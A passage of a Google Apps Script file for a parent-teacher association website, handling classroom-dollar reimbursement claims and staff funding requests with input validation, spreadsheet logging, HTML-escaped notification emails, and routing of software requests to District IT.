  if (!inAllowedDomain_(email)) {
    return {
      ok: false,
      message: 'Only @' + ALLOWED_DOMAIN + ' accounts can file a request. Sign in with your district account and try again.'
    };
  }

  payload = payload || {};
  return payload.type === 'classroom'
    ? submitClassroomClaim_(email, payload)
    : submitFundingRequest_(email, payload);
}

/* ---- Form 1: Classroom Dollars ---- */

function submitClassroomClaim_(email, p) {
  var name     = clean_(p.name, 120);
  var school   = clean_(p.school, 60);
  var grade    = clean_(p.grade, 120);
  var students = parseInt(p.students, 10);
  var receipts = parseFloat(p.receipts);

  if (!name) return { ok: false, message: 'Please enter your name.' };
  if (!school) return { ok: false, message: 'Please choose your school.' };
  if (!grade) return { ok: false, message: 'Please add your grade or department.' };
  if (!isFinite(students) || students < 1) return { ok: false, message: 'Enter your homeroom student count.' };
  if (!isFinite(receipts) || receipts < 0) return { ok: false, message: 'Enter your receipt total.' };
  if (!p.only || !p.once) return { ok: false, message: 'Please confirm both statements before sending.' };

  var allocation = students * CLASSROOM_RATE;
  var reimburse = Math.min(receipts, allocation);
  var stamp = Utilities.formatDate(new Date(), Session.getScriptTimeZone(), 'yyyy-MM-dd HH:mm');

  var sheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName(TABS.CLAIMS);
  if (!sheet) return { ok: false, message: 'The claims tab is missing. Ask the site administrator to run setupSheet().' };

  var lock = LockService.getScriptLock();
  try { lock.waitLock(20000); }
  catch (err) { return { ok: false, message: 'The form is busy. Please try again in a few seconds.' }; }

  var ticketId;
  try {
    ticketId = nextTicketId_(sheet, 'CD');
    sheet.appendRow([
      ticketId, stamp, 'New',
      safeCell_(name), safeCell_(email), safeCell_(school), safeCell_(grade),
      students, allocation, receipts, reimburse,
      p.only ? 'Yes' : 'No', p.once ? 'Yes' : 'No',
      safeCell_(clean_(p.notes, 1500)), '', ''
    ]);
  } finally { lock.releaseLock(); }

  var settings = readSettings_();
  var to = settings.requestEmailClassroom || settings.requestEmail || DEFAULT_REQUEST_EMAIL;

  var detail =
    row_('Name', name) + row_('School', school) + row_('Grade / dept', grade) +
    row_('Homeroom students', students) +
    row_('Allocation', money_(allocation) + '  (' + students + ' \u00d7 ' + money_(CLASSROOM_RATE) + ')') +
    row_('Receipts total', money_(receipts)) +
    row_('To reimburse', money_(reimburse)) +
    (receipts > allocation ? row_('Note', 'Receipts exceed allocation by ' + money_(receipts - allocation) + '.') : '');

  try {
    sendMail_({
      to: to, cc: email, replyTo: email,
      subject: '[' + ticketId + '] Classroom Dollars \u2014 ' + name + ' \u2014 ' + money_(reimburse),
      heading: 'Classroom dollars claim', ticketId: ticketId,
      who: name + ' \u00b7 ' + email, stamp: stamp, detail: detail,
      blocks: [
        { label: 'Confirmed by the teacher', text: 'Receipts cover only the items claimed. This is their only claim this school year.' },
        clean_(p.notes, 1500) ? { label: 'Notes', text: clean_(p.notes, 1500) } : null
      ],
      footer: 'Logged in the "' + TABS.CLAIMS + '" tab. Receipts are handed in separately.'
    });
  } catch (err) {
    console.error('Claim mail failed for ' + ticketId + ': ' + err);
    return { ok: true, ticketId: ticketId,
      message: 'Your claim was recorded as ' + ticketId + ', but the email notification did not go out. ' +
               'Mention the ticket number to a CEPTA officer so they can check.' };
  }

  return { ok: true, ticketId: ticketId,
    message: 'CEPTA has your claim and a copy is in your inbox. Hand your receipts to a CEPTA officer or your school office \u2014 the claim is settled once they are in.' };
}

/* ---- Form 2: Staff Financial Request ---- */

function submitFundingRequest_(email, p) {
  var name   = clean_(p.name, 120);
  var school = clean_(p.school, 60);
  var grade  = clean_(p.grade, 120);
  var item   = clean_(p.item, 200);
  var vendor = clean_(p.vendor, 200);
  var justification = clean_(p.justification, 2000);
  var principal = clean_(p.principal, 120);
  var principalEmail = clean_(p.principalEmail, 160).toLowerCase();
  var price = parseFloat(p.price);
  var qty = parseInt(p.qty, 10);
  var students = parseInt(p.students, 10);

  if (!name) return { ok: false, message: 'Please enter your name.' };
  if (!school) return { ok: false, message: 'Please choose a school.' };
  if (!grade) return { ok: false, message: 'Please add your grade or department.' };
  if (!item) return { ok: false, message: 'Please name the item.' };
  if (!vendor) return { ok: false, message: 'Please name a vendor.' };
  if (!isFinite(price) || price < 0) return { ok: false, message: 'Please enter a valid price.' };
  if (!isFinite(qty) || qty < 1) return { ok: false, message: 'Please enter a quantity of at least 1.' };
  if (!isFinite(students) || students < 1) return { ok: false, message: 'How many students will this benefit?' };
  if (!justification) return { ok: false, message: 'Please say what the money is for.' };
  if (!principal) return { ok: false, message: 'Please name the principal who approved this.' };
  if (!isEmail_(principalEmail) || !inAllowedDomain_(principalEmail)) {
    return { ok: false,
      message: 'The principal\'s email must be an @' + ALLOWED_DOMAIN + ' address. ' +
               'Submissions are copied to that address, so it has to be a district mailbox.' };
  }
  if (!p.approved) return { ok: false, message: 'CEPTA can only review requests a principal has already approved.' };

  /* Software is validated again here, not just in the browser. The form hides
     these questions for other categories, so a submission that claims to be
     software without them did not come from the form as served. */
  var category = clean_(p.category, 60);
  var isSoftware = category === SOFTWARE_CATEGORY;
  var sw = null;

  if (isSoftware) {
    sw = {
      name:      clean_(p.swName, 200),
      buildings: clean_(p.swBuildings, 200),
      impact:    clean_(p.swImpact, 120),
      billing:   clean_(p.swBilling, 120),
      data:      clean_(p.swData, 40),
      signIn:    clean_(p.swSignIn, 120),
      existing:  clean_(p.swExisting, 300),
      users:     clean_(p.swUsers, 20)
    };
    if (!sw.name)      return { ok: false, message: 'Please name the software.' };
    if (!sw.buildings) return { ok: false, message: 'Please pick at least one building. Software has to be building-wide, not an individual account.' };
    if (!sw.impact)    return { ok: false, message: 'Please say whether students use the software.' };
    if (!sw.billing)   return { ok: false, message: 'Please say how the software is billed.' };
    if (!sw.data)      return { ok: false, message: 'Please say whether the software collects student information.' };
  }

  var url = clean_(p.url, 500);
  if (url && !/^https?:\/\//i.test(url)) url = '';

  /* For software the answer is fixed, so it is set here rather than trusted
     from the payload: the District buys it, CEPTA reimburses the District. */
  var fulfil = isSoftware
    ? 'District purchases, CEPTA reimburses the District'
    : clean_(p.fulfil, 80);
  if (!isSoftware && !fulfil) return { ok: false, message: 'Please choose what happens if this is approved.' };

  var total = price * qty;
  /* Reply-to is attacker-controlled text, and it is sent to CEPTA's inbox.
     Only honour it when it is a real address; otherwise fall back to the
     address Google verified. A phone number stays in the body, not the header. */
  var contact = clean_(p.contact, 160);
  var replyTo = isEmail_(contact) ? contact : email;
  var stamp = Utilities.formatDate(new Date(), Session.getScriptTimeZone(), 'yyyy-MM-dd HH:mm');

  var sheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName(TABS.REQUESTS);
  if (!sheet) return { ok: false, message: 'The Requests tab is missing. Ask the site administrator to run setupSheet().' };

  var lock = LockService.getScriptLock();
  try { lock.waitLock(20000); }
  catch (err) { return { ok: false, message: 'The form is busy. Please try again in a few seconds.' }; }

  var ticketId;
  try {
    ticketId = nextTicketId_(sheet, 'REQ');
    sheet.appendRow([
      ticketId, stamp, 'New',
      safeCell_(name), safeCell_(email), safeCell_(replyTo),
      safeCell_(school), safeCell_(grade),
      safeCell_(item), safeCell_(vendor), safeCell_(url),
      price, qty, total, students,
      safeCell_(justification),
      safeCell_(principal), safeCell_(principalEmail), p.approved ? 'Yes' : 'No',
      safeCell_(clean_(p.classroomUsed, 80)), safeCell_(fulfil),
      safeCell_(category), toIsoDate_(p.neededBy),
      safeCell_(clean_(p.recurring, 60)), safeCell_(clean_(p.notes, 2000)),
      safeCell_(sw ? sw.name : ''), safeCell_(sw ? sw.buildings : ''),
      safeCell_(sw ? sw.impact : ''), safeCell_(sw ? sw.billing : ''),
      safeCell_(sw ? sw.data : ''), safeCell_(sw ? sw.signIn : ''),
      safeCell_(sw ? sw.existing : ''), safeCell_(sw ? sw.users : ''),
      sw ? IT_EMAIL : ''
    ]);
  } finally { lock.releaseLock(); }

  var settings = readSettings_();
  var to = settings.requestEmail || DEFAULT_REQUEST_EMAIL;

  var detail =
    row_('Name', name) + row_('School', school) + row_('Grade / dept', grade) +
    row_('Item', item) + row_('Vendor', vendor) +
    (url ? '<tr><td style="padding:7px 14px 7px 0;color:#5d556e;vertical-align:top;">Link</td>' +
      '<td style="padding:7px 0;"><a href="' + escapeHtml_(url) + '">' + escapeHtml_(url) + '</a></td></tr>' : '') +
    row_('Price each', money_(price)) + row_('Quantity', qty) +
    row_('Amount requested', money_(total)) +
    row_('Students benefiting', students) +
    row_('Needed by', toIsoDate_(p.neededBy)) +
    row_('Category', category) +
    row_('One-time / recurring', clean_(p.recurring, 60)) +
    row_('Classroom dollars', clean_(p.classroomUsed, 80)) +
    row_('If approved', fulfil) +
    row_('Principal', principal + ' (' + principalEmail + ')') +
    (contact && !isEmail_(contact) ? row_('Preferred contact', contact) : '');

  var softwareDetail = !sw ? '' :
    row_('Software', sw.name) +
    row_('Buildings', sw.buildings) +
    row_('Student use', sw.impact) +
    row_('Billing', sw.billing) +
    row_('Stores student information', sw.data) +
    (sw.users ? row_('Approximate users', sw.users) : '') +
    (sw.signIn ? row_('Sign-in', sw.signIn) : '') +
    (sw.existing ? row_('Already in use', sw.existing) : '');

  try {
    sendMail_({
      to: to, cc: [email, principalEmail].join(','), replyTo: replyTo,
      subject: '[' + ticketId + '] ' + item + ' \u2014 ' + money_(total) + ' \u2014 ' + school,
      heading: 'Staff financial request', ticketId: ticketId,
      who: name + ' \u00b7 ' + email, stamp: stamp,
      detail: detail + softwareDetail,
      blocks: [
        { label: 'What the money is for', text: justification },
        sw ? { label: 'This is a software request',
               text: 'The District purchases the licence and CEPTA reimburses the District. ' +
                     'A copy has gone to District IT at ' + IT_EMAIL + ' for review. ' +
                     'Nothing should be ordered until IT has signed off.' } : null,
        { label: 'Principal approval', text: principal + ' has approved this request. This email copies them, so a reply-all stands as the approval record.' },
        clean_(p.notes, 2000) ? { label: 'Additional notes', text: clean_(p.notes, 2000) } : null
      ],
      footer: 'Logged in the "' + TABS.REQUESTS + '" tab. Reply to this message to reach the requester.'
    });
  } catch (err) {
    console.error('Request mail failed for ' + ticketId + ': ' + err);
    return { ok: true, ticketId: ticketId,
      message: 'Your request was recorded as ' + ticketId + ', but the email notification did not go out. ' +
               'Mention the ticket number to a CEPTA officer so they can check.' };
  }

  /* District IT gets its own ticket. This is sent separately rather than as a
     cc so the subject reads as a software review request, and so a failure
     here cannot lose the CEPTA submission that already went out. */
  var itSent = false;
  if (sw) {
    try {
      sendMail_({
        to: IT_EMAIL, cc: [email, principalEmail].join(','), replyTo: replyTo,
        subject: 'Software review \u2014 ' + sw.name + ' \u2014 ' + sw.buildings + ' [' + ticketId + ']',
        heading: 'Software review request', ticketId: ticketId,
        who: name + ' \u00b7 ' + email, stamp: stamp,
        detail: softwareDetail +
          row_('Requested by', name + ' (' + school + ', ' + grade + ')') +
          row_('Principal', principal + ' (' + principalEmail + ')') +
          row_('Cost', money_(price) + (qty > 1 ? ' \u00d7 ' + qty + ' = ' + money_(total) : '')) +
          row_('Vendor', vendor) +
          (url ? '<tr><td style="padding:7px 14px 7px 0;color:#5d556e;vertical-align:top;">Link</td>' +
            '<td style="padding:7px 0;"><a href="' + escapeHtml_(url) + '">' + escapeHtml_(url) + '</a></td></tr>' : '') +
          row_('Needed by', toIsoDate_(p.neededBy)),
        blocks: [
          { label: 'Why it is wanted', text: justification },
          { label: 'How this is paid for',
            text: 'CEPTA has been asked to fund this. Per district practice the District purchases the ' +
                  'licence and CEPTA reimburses the District, so this is a purchase request for IT, ' +
                  'not a notification. The requester has been told not to buy anything.' },
          clean_(p.notes, 2000) ? { label: 'Additional notes', text: clean_(p.notes, 2000) } : null
        ],
        footer: 'Sent automatically by the CEPTA request form. Reply to reach the requester.'
      });
      itSent = true;
    } catch (err) {
      console.error('IT mail failed for ' + ticketId + ': ' + err);
    }
  }

  if (sw && !itSent) {
    return { ok: true, ticketId: ticketId,
      message: 'CEPTA has your request as ' + ticketId + ', but the copy to District IT did not go out. ' +
               'Please forward your confirmation email to ' + IT_EMAIL + ' so they can start the review.' };
  }

  if (sw) {
    return { ok: true, ticketId: ticketId,
      message: 'CEPTA has your request, and your principal is copied. District IT has also been sent the ' +
               'software details for review. Remember that the District places the order and CEPTA ' +
               'reimburses the District \u2014 please do not buy anything yourself.' };
  }

  return { ok: true, ticketId: ticketId,
    message: 'CEPTA has your request, and your principal is copied. It goes to the next monthly meeting for approval \u2014 please hold off on buying anything until you hear back.' };
}

/* ------------------------------------------------------------------ */
/* Email                                                               */
/* ------------------------------------------------------------------ */

function escapeHtml_(v) {
  return String(v == null ? '' : v)
    .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;').replace(/'/g, '&#39;');
}

function money_(n) {
  return '$' + Number(n || 0).toFixed(2).replace(/\B(?=(\d{3})+(?!\d))/g, ',');
}

function row_(label, value) {
  if (value === '' || value == null) return '';
  return '<tr>' +
    '<td style="padding:7px 14px 7px 0;color:#5d556e;vertical-align:top;white-space:nowrap;">' +
      escapeHtml_(label) + '</td>' +
    '<td style="padding:7px 0;vertical-align:top;">' + escapeHtml_(value) + '</td></tr>';
}

function block_(label, text) {
  if (!text) return '';
  return '<div style="margin-top:18px;padding-top:18px;border-top:1px solid #e0dcea;">' +
    '<div style="font-size:11px;letter-spacing:.12em;text-transform:uppercase;color:#6d28d9;font-weight:700;margin-bottom:6px;">' +
      escapeHtml_(label) + '</div>' +
    '<div style="white-space:pre-wrap;">' + escapeHtml_(text) + '</div></div>';
}

function sendMail_(o) {
  var blocks = (o.blocks || []).filter(Boolean)
    .map(function (b) { return block_(b.label, b.text); }).join('');

  var body =
    '<div style="font-family:Helvetica,Arial,sans-serif;font-size:15px;line-height:1.55;color:#1c1527;max-width:640px;">' +
      '<div style="background:#2d1b5e;color:#f0ebfa;padding:22px 24px;border-radius:12px 12px 0 0;">' +
        '<div style="font-size:11px;letter-spacing:.16em;text-transform:uppercase;color:#c4b0f0;font-weight:700;">' +
          escapeHtml_(o.heading) + '</div>' +
        '<div style="font-size:24px;font-weight:700;margin-top:6px;letter-spacing:-.5px;">' +
          escapeHtml_(o.ticketId) + '</div>' +
      '</div>' +
      '<div style="border:1px solid #e0dcea;border-top:0;border-radius:0 0 12px 12px;padding:22px 24px;">' +
        '<p style="margin:0 0 4px;"><strong>' + escapeHtml_(o.who) + '</strong></p>' +
        '<p style="margin:0 0 18px;color:#5d556e;font-size:13px;">Submitted ' + escapeHtml_(o.stamp) + '</p>' +
        '<table style="border-collapse:collapse;width:100%;font-size:14px;">' + o.detail + '</table>' +
        blocks +
        '<p style="margin:22px 0 0;color:#5d556e;font-size:13px;">' + escapeHtml_(o.footer) + '</p>' +
      '</div>' +
    '</div>';

  MailApp.sendEmail({
    to: o.to, cc: o.cc, replyTo: o.replyTo,
    subject: o.subject, htmlBody: body, name: 'CEPTA Website'
  });
}

/* ------------------------------------------------------------------ */
/* Spreadsheet menu                                                    */
/* ------------------------------------------------------------------ */

function clearCache() {
  CacheService.getScriptCache().remove('payload');
  SpreadsheetApp.getUi().alert('Cache cleared. The website will show your edits on the next page load.');
}

function onOpen() {
  SpreadsheetApp.getUi()
    .createMenu('CEPTA Website')
    .addItem('Publish changes now', 'clearCache')
    .addSeparator()
    .addItem('First-time setup', 'setupSheet')
    .addToUi();
}
